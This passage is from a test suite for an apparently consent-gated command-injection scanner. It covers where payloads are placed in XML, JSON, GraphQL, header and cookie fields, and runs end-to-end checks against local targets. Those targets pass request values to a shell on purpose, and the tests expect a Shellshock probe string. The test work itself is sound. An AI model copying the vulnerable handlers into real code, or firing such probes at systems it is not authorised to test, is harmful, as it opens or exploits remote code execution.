        failed the log showed a set difference rather than what it had actually
        read. Acceptance is the thing worth asserting anyway, because it is what
        the operator meets.

        With no target named, a value argparse took exits 1 -- `main` then has
        nothing to point at -- and one it refused exits 2."""
        result = self._parse("--verify-body-location", value)
        self.assertIn(result.returncode, (1, 2),
                      f"unexpected exit for {value!r}: {result.stderr[-300:]}")
        return result.returncode != 2

    def test_every_body_encoder_is_offered_by_the_flag(self):
        # The derivation itself...
        self.assertEqual(set(RCEKit.body_location_choices()),
                         set(RCEKit._INJECTION_ENCODERS) - set(RCEKit._NON_BODY_LOCATIONS))
        # ...and that the parser really took every one of them. This is the
        # half that catches someone re-hardcoding the choices, which comparing
        # the helper against the registry cannot: both would still agree.
        for name in RCEKit.body_location_choices():
            self.assertTrue(self._accepts(name),
                            f"{name} is a body encoder the flag refuses")
        self.assertIn("multipart_filename", RCEKit.body_location_choices())
        self.assertIn("xml_cdata", RCEKit.body_location_choices())

    def test_a_value_that_is_not_an_encoder_is_refused(self):
        self.assertFalse(self._accepts("nonsense"))

    def test_an_encoder_that_renders_elsewhere_is_not_a_body_location(self):
        # The near neighbour: deriving the list must not sweep in the URL and
        # header encoders, which have their own flag or no flag at all. Each is
        # a real encoder, so a test that only checked "is it in the registry"
        # would pass while the flag offered it.
        for name in RCEKit._NON_BODY_LOCATIONS:
            self.assertIn(name, RCEKit._INJECTION_ENCODERS, name)
            self.assertNotIn(name, RCEKit.body_location_choices(), name)
            self.assertFalse(self._accepts(name),
                             f"{name} renders somewhere other than the body")

    def test_every_url_location_the_flag_offers_is_a_real_encoder(self):
        # The mirror of the same bug, for the other location flag, whose
        # choices are still written out by hand.
        for name in ("query_value", "url_path", "raw"):
            self.assertIn(name, RCEKit._INJECTION_ENCODERS, name)

    def test_the_documented_filename_value_is_accepted(self):
        # The finding itself: this invocation exited 2 with `invalid choice`
        # while three documents told the operator to use it.
        result = self._parse(
            "--acknowledge-consent", "--verify-url", "http://127.0.0.1:9/?q=FUZZ",
            "--verify-body-location", "multipart_filename", "--methods", "reflected",
            "--environments", "unix", "--contexts", "raw", "--probe-depth", "quick")
        self.assertNotEqual(result.returncode, 2, result.stderr[-400:])
        self.assertNotIn("invalid choice", result.stderr)


class XmlBodyLocationTestCase(unittest.TestCase):
    """The escaping an XML payload needs is a property of its *position*.

    A payload in an attribute has to escape the quote that delimits it; one in
    character data does not; one inside CDATA must not be escaped at all or the
    sink receives `&amp;&amp;` literally. Sent raw, a single `&` or `<` makes
    the body not-well-formed and the request is rejected before anything reads
    the value -- a whole class of sink answering `negative` for a reason that
    has nothing to do with the sink."""

    def setUp(self):
        self.kit = RCEKit()
        self.req = parse_raw_request(RAW_SOAP)

    def _location_for(self, name):
        point = next(p for p in rcekit.enumerate_injection_points(self.req)
                     if p.kind == "xml" and p.name == name)
        _url, _method, data, headers, _label = rcekit.build_request_inputs(
            RAW_SOAP, point=point)
        return self.kit._detect_body_location(data, headers)

    def test_each_shape_of_value_picks_its_own_encoding(self):
        self.assertEqual(self._location_for("soap:Envelope/soap:Body/getUser/name"),
                         "xml_text")
        self.assertEqual(self._location_for("soap:Envelope/soap:Body/getUser/@id"),
                         "xml_attr")
        self.assertEqual(self._location_for("soap:Envelope/soap:Body/getUser/note/cdata()"),
                         "xml_cdata")

    def test_character_data_is_escaped_so_the_parser_hands_the_sink_the_payload(self):
        encoded = self.kit._encode_for_location("; echo a && b <c>", "xml_text")
        self.assertEqual(encoded, "; echo a &amp;&amp; b &lt;c&gt;")

    def test_an_attribute_also_escapes_both_quotes(self):
        encoded = self.kit._encode_for_location("""a"b'c""", "xml_attr")
        self.assertEqual(encoded, "a&quot;b&apos;c")

    def test_cdata_is_left_alone_except_for_the_sequence_that_ends_it(self):
        self.assertEqual(self.kit._encode_for_location("; echo a && b", "xml_cdata"),
                         "; echo a && b")
        # Split across a section boundary, so the bytes the sink receives are
        # unchanged while the section stays open.
        self.assertEqual(self.kit._encode_for_location("x]]>y", "xml_cdata"),
                         "x]]]]><![CDATA[>y")

    def test_an_xml_body_with_no_recognisable_span_falls_through_to_raw(self):
        # Better than guessing an escaping for a marker the scanner cannot
        # place: an envelope the application scrapes with a regex rather than
        # parses needs the payload verbatim.
        self.assertEqual(
            self.kit._detect_body_location("<root><a>x</a></root>",
                                           ["Content-Type: text/xml"]),
            "raw")

    def test_a_json_body_is_still_json_even_with_a_tag_inside_a_string(self):
        self.assertEqual(
            self.kit._detect_body_location('{"a": "<b>FUZZ</b>"}',
                                           ["Content-Type: application/json"]),
            "json_string")

    def test_an_inline_marker_in_a_hand_written_envelope_is_located_too(self):
        # --verify-data with its own FUZZ gets the same treatment as an
        # enumerated point.
        self.assertEqual(
            self.kit._detect_body_location('<a id="FUZZ"><b>x</b></a>',
                                           ["Content-Type: application/soap+xml"]),
            "xml_attr")


class GraphQLPointOrderTestCase(unittest.TestCase):
    """A GraphQL POST spends most of its budget where nothing can be confirmed.

    `variables` carries the values the operation is called with, and those reach
    resolvers. `query` is the operation document itself: a payload there
    *replaces* it, so the server answers with a parse error before a resolver
    runs, and `operationName` then names an operation that is no longer in the
    document. On the capture this was measured against, those two were two
    points of five -- each one a full probe ladder.

    They are reordered, never dropped. A server that logs the query document
    before parsing it is reachable through exactly that field, which is the
    route Log4Shell took through access logs.
    """

    PAYLOAD = {
        "operationName": "Search",
        "query": "query Search($term: String!) { search(term: $term) { id } }",
        "variables": {"term": "hello", "limit": 10, "filter": {"lang": "en"}},
    }

    def _names(self, payload):
        return [p.name for p in rcekit.enumerate_injection_points(
            _graphql_capture(payload)) if p.kind == "json"]

    def test_variables_are_tried_before_the_operation_document(self):
        names = self._names(self.PAYLOAD)
        self.assertLess(names.index("variables.filter.lang"), names.index("query"))
        self.assertLess(names.index("variables.term"), names.index("operationName"))

    def test_nothing_is_dropped_and_the_structural_fields_come_last(self):
        # Reach is not traded for yield: a full run still tests both.
        names = self._names(self.PAYLOAD)
        self.assertEqual(sorted(names),
                         sorted(["operationName", "query", "variables.term",
                                 "variables.limit", "variables.filter.lang"]))
        self.assertEqual(names[-2:], ["operationName", "query"])

    def test_variables_keep_their_document_order_among_themselves(self):
        names = self._names(self.PAYLOAD)
        self.assertEqual(names[:3],
                         ["variables.term", "variables.limit", "variables.filter.lang"])

    def test_a_search_api_carrying_both_keys_is_not_treated_as_graphql(self):
        """The keys alone do not make it GraphQL.

        A search API posting `{"query": "red shoes", "variables": {...}}` has a
        real injection point in `query`. Demoting it behind every variable is
        one that a bounded `--max-points` run drops outright -- reach traded
        away on a guess about the endpoint."""
        names = self._names({"query": "red shoes",
                             "variables": {"size": 42, "colour": "red"}})
        self.assertEqual(names[0], "query",
                         f"a search body was reordered as GraphQL: {names}")

    def test_a_query_that_is_a_keyword_without_a_selection_set_is_not_a_document(self):
        names = self._names({"query": "mutation", "variables": {"a": 1}})
        self.assertEqual(names[0], "query")

    def test_the_shorthand_form_is_still_recognised(self):
        # `{ me { id } }` carries no operation keyword and is a GraphQL
        # document all the same.
        names = self._names({"query": "{ me { id } }", "variables": {"a": 1, "b": 2}})
        self.assertEqual(names[-1], "query")

    def test_a_leading_comment_does_not_hide_the_document(self):
        names = self._names({"query": "# saved by the IDE\nquery S { me { id } }",
                             "variables": {"a": 1}})
        self.assertEqual(names[-1], "query")

    def test_a_plain_json_body_with_a_query_field_is_not_reordered(self):
        # `{"query": ...}` alone is as likely to be a search API, and there the
        # query field is the one worth testing first.
        self.assertEqual(self._names({"query": "shoes", "page": 1}), ["query", "page"])

    def test_a_graphql_body_without_variables_keeps_its_query_point(self):
        self.assertIn("query", self._names({"query": "{ me { id } }"}))


class InjectionPointPlacementTestCase(unittest.TestCase):
    """Each kind is rewritten in its own serialization, so the value is escaped
    by the layer that owns it rather than blanket-encoded for all of them."""

    def setUp(self):
        self.req = parse_raw_request(RAW_CAPTURE)

    def _place(self, kind, name):
        if kind == "json":
            # JSON points are addressed by tokens, so take the real enumerated
            # point rather than hand-building one — that is the pairing that
            # actually runs.
            point = next((p for p in rcekit.enumerate_injection_points(self.req)
                          if p.kind == "json" and p.name == name),
                         rcekit.InjectionPoint("json", name, name, ()))
        else:
            point = rcekit.InjectionPoint(kind, name, f"{kind} '{name}'")
        return rcekit.place_injection_point(
            self.req["target"], self.req["headers"], self.req["body"], point, "FUZZ")

    def test_query_value_is_replaced_in_place(self):
        target, _, _ = self._place("query", "view")
        self.assertEqual(target, "/cgi-bin/status?view=FUZZ&lang=en")

    def test_a_nested_json_leaf_is_replaced_and_the_body_stays_valid_json(self):
        _, _, body = self._place("json", "user.profile.name")
        self.assertEqual(json.loads(body)["user"]["profile"]["name"], "FUZZ")
        self.assertEqual(json.loads(body)["tags"], ["a", 2])

    def test_a_json_array_element_is_replaced_by_index(self):
        _, _, body = self._place("json", "tags[1]")
        self.assertEqual(json.loads(body)["tags"], ["a", "FUZZ"])

    def test_one_cookie_crumb_is_replaced_and_the_others_survive(self):
        _, headers, _ = self._place("cookie", "theme")
        cookie = next(v for n, v in headers if n.lower() == "cookie")
        self.assertIn("sid=abc123", cookie)
        self.assertIn("theme=FUZZ", cookie)

    def test_a_header_value_is_replaced_whole(self):
        _, headers, _ = self._place("header", "User-Agent")
        self.assertEqual(dict((n, v) for n, v in headers)["User-Agent"], "FUZZ")

    def test_a_path_segment_is_replaced_and_the_query_survives(self):
        target, _, _ = self._place("path", "1")
        self.assertEqual(target, "/FUZZ/status?view=summary&lang=en")

    def test_a_point_that_is_no_longer_there_returns_none(self):
        self.assertIsNone(self._place("query", "nosuchparam"))
        self.assertIsNone(self._place("json", "user.missing"))
        self.assertIsNone(self._place("header", "X-Absent"))

    def test_build_request_inputs_accepts_a_point(self):
        point = rcekit.InjectionPoint("header", "User-Agent", "header 'User-Agent'")
        url, method, data, headers, injection = build_request_inputs(
            RAW_CAPTURE, scheme="https", point=point)
        self.assertEqual(url, "https://target.example/cgi-bin/status?view=summary&lang=en")
        self.assertEqual(method, "POST")
        self.assertEqual(injection, "header 'User-Agent'")
        self.assertIn("User-Agent: FUZZ", headers)
        # Host and Content-Length are rebuilt by the delivery layer.
        self.assertFalse([h for h in headers if h.lower().startswith(("host:", "content-length:"))])

    def test_a_point_wins_over_a_leftover_inline_marker(self):
        # Otherwise enumeration would test the same place for every candidate.
        raw = RAW_CAPTURE.replace("lang=en", "lang=FUZZ")
        point = rcekit.InjectionPoint("query", "view", "query param 'view'")
        url, _, _, _, injection = build_request_inputs(raw, scheme="https", point=point)
        self.assertIn("view=FUZZ", url)
        self.assertEqual(injection, "query param 'view'")


class DuplicateMarkerTestCase(unittest.TestCase):
    """A capture that already carries `FUZZ` had the payload put in two places.

    The delivery layer substitutes at *every* occurrence of the marker, which is
    right for a marker the operator wrote -- two `FUZZ` in a request mean both --
    and wrong for one RCEKit inserted. Enumeration places its own marker at a
    chosen point and a point wins over an inline marker by design, so a capture
    containing the literal `FUZZ` ended up with two: the payload landed in a
    field nobody selected, and a confirmation could not be attributed to the
    point under test.

    `-p NAME` never reached this, and that is the near neighbour worth pinning:
    a pre-existing marker sends it down the *inline* path instead, where every
    occurrence is the operator's and replacing all of them is the whole point."""

    def _built(self, ctype, body, kind, name, query=""):
        raw = (f"POST /s{query} HTTP/1.1\r\nHost: t.example\r\n"
               f"Content-Type: {ctype}\r\n\r\n{body}")
        mark = rcekit.unique_marker() if "FUZZ" in raw else "FUZZ"
        point = next(p for p in rcekit.enumerate_injection_points(parse_raw_request(raw))
                     if p.kind == kind and p.name == name)
        url, _m, data, hdrs, _l = rcekit.build_request_inputs(raw, point=point, mark=mark)
        return RCEKit(), url, data, hdrs, mark, point

    def test_the_marker_is_recognisable_and_cannot_be_in_a_capture(self):
        first, second = rcekit.unique_marker(), rcekit.unique_marker()
        self.assertTrue(first.startswith("FUZZ"), "a marked request should still read as marked")
        self.assertNotEqual(first, second, "a fresh marker per call")
        self.assertTrue(first[4:].isalnum(), "must survive every carrier's escaping")
        self.assertGreater(len(first), len("FUZZ"))

    def test_the_payload_lands_once_in_each_body_kind(self):
        for ctype, body, kind, name, untouched in [
            ("text/xml", "<root><doc><![CDATA[FUZZ]]></doc><cmd>a</cmd></root>",
             "xml", "root/cmd", "<![CDATA[FUZZ]]>"),
            ("application/json", '{"note": "FUZZ", "cmd": "a"}',
             "json", "cmd", '"note": "FUZZ"'),
            ("application/x-www-form-urlencoded", "note=FUZZ&cmd=a",
             "form", "cmd", "note=FUZZ"),
        ]:
            kit, url, data, hdrs, mark, point = self._built(ctype, body, kind, name)
            location = (f"xml_{point.span}" if point.kind == "xml"
                        else kit._detect_body_location(data, hdrs, mark))
            _t, rendered, _h = kit._build_verify_request(
                "PAYLOAD", url, data, hdrs, "query_value", location, mark)
            sent = rendered.decode()
            self.assertEqual(sent.count("PAYLOAD"), 1, f"{kind}: {sent}")
            self.assertIn(untouched, sent, f"{kind}: the captured value must go as captured")

    def test_the_payload_lands_once_in_a_query_string(self):
        kit, url, data, hdrs, mark, _p = self._built(
            "text/plain", "x", "query", "cmd", query="?note=FUZZ&cmd=a")
        target, _b, _h = kit._build_verify_request(
            "PAYLOAD", url, data, hdrs, "raw", "raw", mark)
        self.assertEqual(target.count("PAYLOAD"), 1, target)
        self.assertIn("note=FUZZ", target)

    def test_a_capture_without_the_marker_still_uses_fuzz(self):
        # The near neighbour of every case above, and the reason the swap is
        # conditional: FUZZ is what the exports, the docs and the inline path
        # all name, so it is left alone wherever it cannot collide.
        raw = ("POST /s HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/json\r\n\r\n" '{"note": "x", "cmd": "a"}')
        self.assertNotIn("FUZZ", raw)
        point = next(p for p in rcekit.enumerate_injection_points(parse_raw_request(raw))
                     if p.kind == "json" and p.name == "cmd")
        _u, _m, data, _h, _l = rcekit.build_request_inputs(raw, point=point, mark="FUZZ")
        self.assertEqual(data, '{"note": "x", "cmd": "FUZZ"}')

    def test_naming_a_param_in_a_marked_capture_still_takes_the_inline_path(self):
        # Unchanged on purpose. `-p` cannot produce the collision because a
        # pre-existing marker wins before the parameter is ever placed, so
        # giving it a marker of its own would change which place is tested.
        raw = ("POST /s HTTP/1.1\r\nHost: t.example\r\n"
               "Content-Type: application/json\r\n\r\n" '{"note": "FUZZ", "cmd": "a"}')
        _u, _m, data, _h, injection = rcekit.build_request_inputs(raw, param="cmd")
        self.assertEqual(injection, "inline marker")
        self.assertEqual(data, '{"note": "FUZZ", "cmd": "a"}')

    def test_an_operator_who_wrote_two_markers_still_gets_both(self):
        # The behaviour the unbounded substitution exists for.
        kit = RCEKit()
        _t, rendered, _h = kit._build_verify_request(
            "P", "http://t.example/s", '{"a": "FUZZ", "b": "FUZZ"}',
            ["Content-Type: application/json"], "query_value", "json_string")
        self.assertEqual(rendered.decode().count("P"), 2)

    # Where `mark` sits in each signature it was threaded through. Pinned as an
    # index rather than as "last", which is what this asserted until a second
    # parameter was appended after it: inserting one *before* `mark` moves it
    # and fails here, which is the rule, while appending one after leaves every
    # existing slot where it was and is allowed.
    MARK_SLOTS = {
        "run_detection": 14,
        "run_verification": 11,
        "_fire": 9,
        "_fire_channels": 9,
        # `_escalate` is not here any more, and not because the rule was
        # relaxed: it no longer takes `mark`, or any other delivery parameter.
        # 3.9.0 replaced all nine with one `ProbeDelivery`, which is the defect
        # this guard exists for removed at the source rather than pinned in
        # place. `test_escalate_takes_a_delivery_not_a_parameter_list` below
        # holds that shape, so re-admitting one of them fails there instead.
        "_detect_body_location": 3,
    }

    def test_escalate_takes_a_delivery_not_a_parameter_list(self):
        """The nine delivery parameters became one object, and stay one.

        This guard's own history is the argument: `mark` was once inserted into
        `run_detection` where it belonged by meaning, which moved `config` and
        `rng` along by one, and a caller passing `config` positionally bound a
        dict to `mark`. A bundle cannot do that. Re-admitting any of the nine to
        `_escalate` would start the leak again, so the absence is asserted
        rather than assumed."""
        import inspect
        params = list(inspect.signature(RCEKit._escalate).parameters)
        self.assertIn("delivery", params)
        self.assertEqual(params.index("delivery"), 4,
                         "the delivery sits where the parameter list it replaced began")
        for leaked in ("url", "method", "data", "headers", "url_location",
                       "body_location", "mark", "header_location"):
            self.assertNotIn(
                leaked, params,
                f"{leaked} is back in _escalate's signature, so the delivery bundle "
                "has leaked and the positional-shift defect can recur")

    def test_threading_the_marker_moved_no_existing_positional_slot(self):
        """Nothing was ever inserted mid-signature, only appended.

        Inserting moves every later parameter along by one, and a caller passing
        one of those positionally then binds the wrong value: `run_detection`'s
        `config` landed in `mark`, and the first delivery raised `TypeError`
        from `str.replace`.

        Pinned per signature, because the fix for `run_detection` puts `mark`
        somewhere its meaning does not suggest -- so the next person to tidy it
        needs this to fail.

        It asserted `mark` was *last* until `header_location` was appended after
        it. That was a proxy for the rule rather than the rule: what must not
        change is where the parameters that already existed sit, and the index
        pins exactly that. Confirmed by mutation -- moving `mark` next to
        `body_location`, where its meaning belongs, fails here.

        A clause asserting that anything appended after `mark` carries a default
        was written and removed: Python already refuses a non-defaulted
        parameter after a defaulted one, so it could not fail.
        `test_a_caller_passing_config_positionally_still_gets_config` is this
        same invariant checked through an actual binding rather than through the
        shape of the signature, and it is the one that would catch a real
        break."""
        import inspect
        for name, slot in self.MARK_SLOTS.items():
            params = list(inspect.signature(getattr(RCEKit, name)).parameters)
            self.assertEqual(
                params.index("mark"), slot,
                f"{name}: mark moved from slot {slot} to {params.index('mark')}, "
                f"which shifts every parameter after it")

    def test_a_caller_passing_config_positionally_still_gets_config(self):
        # The break this ordering exists to prevent, stated as the call that
        # broke: `config` was the twelfth positional argument after `self`.
        import inspect
        config = {"probe_depth": "quick"}
        bound = inspect.signature(RCEKit.run_detection).bind(
            RCEKit(), iter([]), "http://t.example/x?q=FUZZ", ["reflected"],
            "GET", None, None, 0.0, 1.0, 1, "query_value", None, config)
        self.assertEqual(bound.arguments.get("config"), config)
        self.assertNotIn("mark", bound.arguments,
                         "mark must fall back to its default, not eat config")


class EnumerationEndToEndTestCase(unittest.TestCase):
    """The acceptance case: a sink reachable only through a header, found with
    `-p all` and no manual header selection."""

    def _run(self, *args):
        return subprocess.run(
            [sys.executable, str(SCRIPT), *args],
            cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=300)

    def test_a_header_only_sink_is_found_without_naming_the_header(self):
        import os
        import tempfile

        def route(method, path, params, headers, body):
            pipe = sh_popen("echo CGI " + headers.get("User-Agent", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text(
                "POST /cgi-bin/status?view=summary HTTP/1.1\n"
                f"Host: {host}\n"
                "User-Agent: Mozilla/5.0\n"
                "Cookie: sid=abc123\n"
                "Content-Type: application/json\n"
                "\n"
                '{"user": {"name": "ali"}}\n')
            result = self._run("--acknowledge-consent", "-r", str(capture), "-p", "all",
                               "--methods", "reflected", "--environments", "unix",
                               "--max-payloads", "12")

        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        # It enumerated rather than needing the sink named...
        self.assertIn("query param 'view'", result.stdout)
        self.assertIn("JSON field 'user.name'", result.stdout)
        self.assertIn("cookie 'sid'", result.stdout)
        # ...it said what the run would cost before sending it...
        self.assertRegex(result.stdout, r"\[detect\] cost: \d+ points x ~\d+ probes")
        # ...and the finding names the point that worked.
        self.assertIn("EXECUTED (", result.stdout)
        self.assertIn("at header 'User-Agent'", result.stdout)

    def test_sink_shape_env_narrows_the_cli_to_the_one_shape_that_can_confirm(self):
        """The `env` rung, driven the way an operator drives it.

        The unit tests prove the rung narrows the probe list. This proves the
        flag survives the whole path -- `parse_sink_shapes`, the config, the
        printed plan, the engine -- against a CGI that only a value beginning
        `() {` can reach. A rung the CLI cannot actually select would pass
        every test above it."""
        import tempfile

        def route(method, path, params, headers, body):
            agent = headers.get("User-Agent", "")
            script = "<html>status ok</html>"
            if not agent.startswith("() {"):
                return 200, script
            trailing = agent.split("}", 1)[1].lstrip("; ")
            pipe = sh_popen(trailing + " 2>&1")
            out = pipe.read()
            pipe.close()
            _h, blank, rendered = out.partition(chr(10) + chr(10))
            if not blank:
                return 500, "malformed header from script"
            return 200, rendered + script

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /cgi-bin/status HTTP/1.1\n"
                               f"Host: {host}\n"
                               "User-Agent: Mozilla/5.0\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "-p", "User-Agent", "--methods", "reflected",
                               "--request-scheme", "http",
                               "--environments", "unix", "--contexts", "raw",
                               "--sink-shape", "env")

        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        # The plan names the rung it is about to try, and only that one...
        self.assertIn("env", result.stdout)
        self.assertNotIn("'; ' -- mid-command concatenation", result.stdout)
        # ...and the sink is reached by the one shape that can reach it.
        self.assertIn("EXECUTED (", result.stdout)
        self.assertIn("() { :;};", result.stdout)

    def test_narrowing_to_a_rung_this_dialect_lacks_tests_nothing_and_says_so(self):
        """Narrowed to a rung the pinned dialect has no shape for, the run must
        say it tested nothing rather than come back clean.

        What this does *not* pin, because it passes with the clause removed:
        the `SINK_SHAPE_ENV_DIALECTS` term in `effective_sink_shapes`. A pinned
        non-unix `--sink-env` already routes every carrier to the cmd.exe or
        PowerShell branch of `build_probes`, which never reaches
        `_shellshock_probes`, so no probe is built either way. That term is
        about the printed plan naming a rung that will not be tried, and
        `test_a_dialect_that_does_not_parse_its_environment_has_no_rung` is
        where it is measured. Said here because the first draft of this test
        claimed otherwise and passed while measuring nothing."""
        import tempfile

        def route(method, path, params, headers, body):
            return 200, "<html>status ok</html>"

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /cgi-bin/status HTTP/1.1\n"
                               f"Host: {host}\n"
                               "User-Agent: Mozilla/5.0\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "-p", "User-Agent", "--methods", "reflected",
                               "--request-scheme", "http",
                               "--environments", "windows", "--contexts", "raw",
                               "--sink-env", "windows", "--sink-shape", "env")

        self.assertIn("NOTHING WAS TESTED", result.stdout)
        self.assertNotIn("EXECUTED (", result.stdout)
        # Non-zero, so a script cannot read an untested run as a clean one.
        self.assertNotEqual(result.returncode, 0, result.stdout[-2000:])

    def test_a_narrowing_that_leaves_no_rung_says_so_before_the_traffic(self):
        """The plan is the audit an operator reads *instead of* inferring the
        run from the traffic, so it is the one output that must not disagree
        with it.

        Measured before the fix, with `--sink-shape sq --sink-env windows`:
        cmd.exe has no quote-breakout rung, the run sent 0 probes, and the plan
        listed all 7 under a `sink shapes:` header with nothing after the
        colon. The end-of-run `NOTHING WAS TESTED` was already right; the
        before-the-traffic half was not."""
        import tempfile

        def route(method, path, params, headers, body):
            return 200, "<html>status ok</html>"

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /s?q=FUZZ HTTP/1.1\n"
                               f"Host: {host}\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "-p", "q", "--methods", "reflected",
                               "--request-scheme", "http",
                               "--environments", "windows",
                               "--sink-env", "windows", "--sink-shape", "sq")

        self.assertIn("[config] sink shapes: none", result.stdout)
        self.assertIn("no rung survives the narrowing", result.stdout)
        # Not one rung line, where it used to print every one of them.
        for rung in rcekit.SINK_SHAPE_RUNGS:
            self.assertNotIn(f"[detect]   {rung} ", result.stdout, rung)
        # And the two halves of the run agree with each other.
        self.assertIn("sent 0 probes", result.stdout)
        self.assertIn("NOTHING WAS TESTED", result.stdout)
        self.assertNotEqual(result.returncode, 0, result.stdout[-2000:])

    def _empty_ladder_run(self, *methods):
        """A run whose sink-shape ladder is empty, with `methods` selected.

        cmd.exe has no quote-breakout rung, so `--sink-shape sq --sink-env
        windows` leaves nothing for the four methods that ride the ladder."""
        import tempfile

        def route(method, path, params, headers, body):
            return 200, "<html>status ok</html>"

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /s?q=FUZZ HTTP/1.1\n"
                               f"Host: {host}\n\n")
            return self._run("--acknowledge-consent", "-r", str(capture),
                             "-p", "q", "--methods", ",".join(methods),
                             "--request-scheme", "http",
                             "--environments", "windows", "--contexts", "raw",
                             "--sink-env", "windows", "--sink-shape", "sq",
                             "--max-payloads", "1")

    def test_the_empty_ladder_predicts_the_whole_run_only_when_it_may(self):
        """The ladder decides four of the nine methods, so it cannot speak for
        a run that selected one of the other five.

        Measured before this was conditioned: `--methods reflected,eval` with
        an empty ladder printed `this run will report NOTHING WAS TESTED` and
        then reported `sent 1 probes (1 result(s)): negative=1`, exiting 0.
        That is the pre-flight plan contradicting the traffic -- the defect the
        empty-ladder line was added to fix, reintroduced by the line itself."""
        # Both halves read the *plan line*, not stdout. The end-of-run
        # `[!] No probes were built, so NOTHING WAS TESTED` carries the same
        # words, so a stdout-wide assertion passes whether or not the plan
        # made the prediction -- measured: with the condition forced to
        # `False` for every run, a stdout-wide check stayed green and the
        # mutant survived.
        shell_only = self._empty_ladder_run("reflected")
        self.assertIn("NOTHING WAS TESTED", self._plan_line(shell_only))
        self.assertIn("sent 0 probes", shell_only.stdout)
        self.assertNotEqual(shell_only.returncode, 0, shell_only.stdout[-2000:])

        # The near neighbour, and the finding: `eval` does not ride the ladder.
        mixed = self._empty_ladder_run("reflected", "eval")
        line = self._plan_line(mixed)
        self.assertIn("do not ride the ladder", line)
        # The prediction is withheld where it would be wrong...
        self.assertNotIn("NOTHING WAS TESTED", line)
        # ...and the traffic is what the plan declined to predict about.
        self.assertIn("sent 1 probes", mixed.stdout)
        self.assertEqual(mixed.returncode, 0, mixed.stdout[-2000:])

    def _plan_line(self, result):
        """The empty-ladder plan line, or a failure naming what was printed."""
        for line in result.stdout.splitlines():
            if "no rung survives the narrowing" in line:
                return line
        self.fail("no empty-ladder plan line in:\n" + result.stdout[-2000:])

    def test_a_narrowing_that_leaves_a_rung_still_prints_it(self):
        """The near neighbour: the fix must not silence the plan for every
        narrowed run, which is how a one-word change here could go wrong and
        still pass the test above.

        `--sink-shape sep` and not `sq`, which is what the first draft of this
        test used and why it failed: an explicit `--contexts` subtracts the
        quote and substitution rungs, because those rungs ride carriers the
        enumerator only adds when the contexts are left open. So
        `--contexts raw --sink-shape sq` is a *second* route into the empty
        case rather than a one-rung run -- measured, not assumed."""
        import tempfile

        def route(method, path, params, headers, body):
            return 200, "<html>status ok</html>"

        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text("GET /s?q=FUZZ HTTP/1.1\n"
                               f"Host: {host}\n\n")
            result = self._run("--acknowledge-consent", "-r", str(capture),
                               "-p", "q", "--methods", "reflected",
                               "--request-scheme", "http",
                               "--environments", "unix", "--contexts", "raw",
                               "--sink-env", "unix", "--sink-shape", "sep",
                               "--max-payloads", "4")

        self.assertIn("[config] sink shapes: sep", result.stdout)
        self.assertNotIn("no rung survives the narrowing", result.stdout)
        self.assertIn("[config]   sep ", result.stdout)
        self.assertNotIn("[detect]   chain ", result.stdout)
        self.assertNotIn("NOTHING WAS TESTED", result.stdout)

    def _soap_run(self, path, body=None):
        """Point the whole CLI at a SOAP endpoint that shells its `<name>`.

        The target parses the envelope, so it undoes the XML escaping the
        delivery layer applied -- which is the half a unit test of the encoder
        cannot show. `&amp;` has to arrive at the sink as `&`, or a payload
        carrying a separator reaches a shell that never sees it."""
        import tempfile

        name_re = re.compile(r"<name>(.*?)</name>", re.S)

        def route(method, path_, params, headers, body_):
            match = name_re.search(body_ or "")
            value = match.group(1) if match else ""
            for entity, char in (("&lt;", "<"), ("&gt;", ">"), ("&quot;", '"'),
                                 ("&apos;", "'"), ("&amp;", "&")):
                value = value.replace(entity, char)
            if path_.startswith("/vuln"):
                pipe = sh_popen("echo " + value + " 2>&1")
                out = pipe.read()
                pipe.close()
            else:  # /reflect: echo the value, never execute it
                out = value
            return 200, f"<?xml version=\"1.0\"?><Envelope><Body><r>{out}</r></Body></Envelope>"

        envelope = body if body is not None else (
            '<?xml version="1.0"?><Envelope><Body>'
            '<getUser id="42"><name>alice</name></getUser></Body></Envelope>')
        with local_target(route) as base, tempfile.TemporaryDirectory() as tmp:
            host = base.split("//", 1)[1]
            capture = Path(tmp) / "request.txt"
            capture.write_text(f"POST {path} HTTP/1.1\nHost: {host}\n"
                               "Content-Type: text/xml; charset=utf-8\n\n" + envelope)
            return self._run("--acknowledge-consent", "-r", str(capture),
                             "--auto-params", "xml", "--methods", "reflected",
                             "--request-scheme", "http", "--environments", "unix",
                             "--contexts", "raw", "--probe-depth", "quick")

    def test_a_soap_element_sink_is_found_and_confirmed_end_to_end(self):
        result = self._soap_run("/vuln")
        self.assertEqual(result.returncode, 0, result.stdout[-2000:])
        # It enumerated the envelope rather than reading it as a form...
        self.assertIn("XML element 'Envelope/Body/getUser/name'", result.stdout)
        self.assertIn("XML attribute 'Envelope/Body/getUser/@id'", result.stdout)
        # ...so no form point claimed the body, which is the regression: the
        # envelope used to yield exactly one, named after its prolog.
        self.assertNotIn("body param", result.stdout)
        # ...and the finding names the XML point that worked.
        self.assertIn("EXECUTED (", result.stdout)
        self.assertIn("at XML element 'Envelope/Body/getUser/name'", result.stdout)

    def test_a_soap_endpoint_that_only_echoes_is_never_confirmed(self):
        # The other half of the gate. The same envelope, the same probes, a
        # target that returns the value instead of running it.
        result = self._soap_run("/reflect")
